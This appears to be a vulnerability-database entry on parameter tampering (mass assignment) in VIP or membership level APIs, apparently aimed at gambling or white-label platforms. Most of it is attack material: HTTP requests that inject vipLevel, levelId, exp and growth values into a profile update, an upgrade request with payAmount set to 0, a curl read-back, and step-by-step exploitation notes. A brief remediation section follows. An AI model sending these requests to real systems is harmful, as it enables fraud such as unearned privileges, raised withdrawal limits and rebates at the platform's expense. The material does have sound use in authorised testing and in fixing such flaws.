---
title: VIP/Level API Parameter Tampering (Free High-Level Privileges)
cve: None (business logic)
severity: high
cvss: 8.1
product: In-house membership system (gambling/white-label)
versions: Any
ports: 80, 443
keywords: vip, level, level, privileges, parameter tampering, membership
entry: /api/user/level or vipLevel/levelId in profile update
verified: false
sources: Compiled from public sources (business logic, no CVE)
---

## Fingerprint

```
/api/user/info        → returns vipLevel / levelId / exp / growth
/api/user/update      → request body may accept the same parameters
/api/vip/upgrade      → upgrade endpoint
```

## Prerequisites

- A regular member account; ability to capture a profile update or upgrade request.

## PoC

```http
### 1) Inject level fields into profile update
POST /api/user/update HTTP/1.1
Authorization: Bearer <token>
Content-Type: application/json

{"nickname":"x","vipLevel":9,"levelId":9,"exp":9999999,"growth":9999999}
```

```http
### 2) Specify target level directly via the upgrade endpoint
POST /api/vip/upgrade HTTP/1.1

{"levelId":9,"payAmount":0,"couponId":null}
```

```bash
# 3) Read back to confirm
curl -s https://target/api/user/info -H "Authorization: Bearer <token>" | jq '.data.vipLevel,.data.levelId'
# Verdict: read-back shows 9 = hit; still original level = backend whitelist blocked it
```

## Exploitation Steps

1. First try 1 (profile update), confirm via read-back;
2. If that fails, try 2 (upgrade endpoint), note `payAmount:0`;
3. High levels often carry "withdrawal limits/rebate rates/dedicated support" — a change in privileges is the impact proof;
4. Evidence: request + read-back of the level fields.

## Remediation and Mitigation

- Level should be computed server-side only from cumulative turnover; whitelist fields on the update endpoint.
- Upgrade endpoint should validate the payment order against the level mapping table.

## References

- OWASP Mass Assignment; CWE-915.
